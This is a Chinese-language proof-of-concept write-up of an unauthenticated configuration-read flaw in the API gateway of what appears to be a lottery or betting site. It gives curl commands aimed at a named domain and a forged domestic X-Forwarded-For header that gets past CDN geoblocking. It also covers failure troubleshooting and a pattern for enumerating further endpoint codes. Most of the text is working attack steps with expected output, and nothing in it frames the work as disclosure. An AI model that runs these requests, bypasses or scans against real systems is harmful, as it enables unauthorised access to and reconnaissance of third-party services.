# NG 盘口 sbin 网关 03A08 未授权读取全量站点配置

## 结论

`sbin` 网关按 URL 里的 `jkids` 业务码路由。`03A08` 不需要任何 token / Cookie，`jkparam` 传空对象 `{}` 就返回整站配置：

- 广告 banner（图片 + 跳转 + activity_code）
- 活动列表与活动码（`monthly_feedback` / `mm28_bet_gift` / `new_old_first_charge` 等）
- 全部彩种游戏（gid、标题、图、在线人数）
- 悬浮活动、客服/logo 资源、OSS 存储域名、三方浮标

响应头同时带 `access-control-allow-origin: *`，浏览器里任意源也能直接读。

配合"业务码即路由"的设计，同一网关可横向枚举其它码（`02A0x / 03A0x / 04A0x` 已被证实存在）。

## 前置

- 请求必须带一个**国内** `X-Forwarded-For`（实测 `223.5.5.5`）。CDN 边缘对非白名单出口 IP 一律 403 自建页，是地域/路径级拦截而不是频率。
- 无需账号。

## 复现

```bash
# 0) 阴性对照 1：不带 XFF → CDN 403
curl -sk -o /dev/null -w '%{http_code}\n' -X POST \
  'https://11123321.wnaje.com/api/sbin?jkids=03A08' --data 'jkid=03A08&jkparam=%7B%7D'

# 1) 带国内 XFF 回源
curl -sk -H 'X-Forwarded-For: 223.5.5.5' -X POST \
  'https://11123321.wnaje.com/api/sbin?jkids=03A08' \
  --data 'jkid=03A08&jkparam=%7B%7D' -o resp.json -w '%{http_code} %{size_download}\n'

# 2) 阴性对照 2：未知业务码
curl -sk -H 'X-Forwarded-For: 223.5.5.5' -X POST \
  'https://11123321.wnaje.com/api/sbin?jkids=ZZZ99' \
  --data 'jkid=ZZZ99&jkparam=%7B%7D'
```

## 预期回显

```
0) 403                             # CDN：您的请求被阻断了 / Your IP <出口IP>
1) 200 19427
   x-req-id: 6ae98e02_PS-SIN-04d5f18...
   access-control-allow-origin: *
   {"root":{"code":"1","message":"","result":[{"banners":[...],"games":[{"id":"...","gid":117,
     "title":"...","des2":"5437","des3":"人在玩"}],"activities":[...],"floating_activity_list":[...]}]}}
2) 200 55
   {"root":{"code":"0","message":"ERROR 001"}}
```

## 判据

| 现象 | 结论 |
|---|---|
| 200 + code:"1" + result 含 banners/games/activities | 未授权读取成立 |
| 200 + `ERROR 001` | 业务码不存在或写错 |
| 403 自建页带出口 IP | XFF 被剥或 CDN 侧前置未绕过 |
| 200 + `ERROR 005` 之类参数码 | 接口已加签名校验，需补 jkparam 签名 |

**必须做阴性对照**：未知码恒回 `ERROR 001`，有它才能证明 `code:1` 是接口真实执行而不是网关兜底。

## 失败时的常见原因

- 漏了 `X-Forwarded-For`：直接停在 CDN 403。
- XFF 填了境外 IP：仍按地域拦。
- `jkparam` 没 URL 编码（`{}` 要写成 `%7B%7D`），后端解析失败。
- 证书自签没加 `-k`（或 python 没关校验）。
- 走的域名是边缘而非源站，且该边缘地域策略不同：换另一条线路源域名再试。

## 横向枚举

业务码是明文递增型，按 `0[0-9]A[0-9]{2}` 扫描，`code:"1"` 即接口存在。未实现码固定 `ERROR 001`，可据此降噪。

## 证伪条件

接口后续加签名校验（回 `ERROR 005` 等）而空 `jkparam` 不再 code:1；或 CDN 取消地域白名单导致 XFF 不再是必需前置（漏洞本身仍成立，只是复现路径变短）。
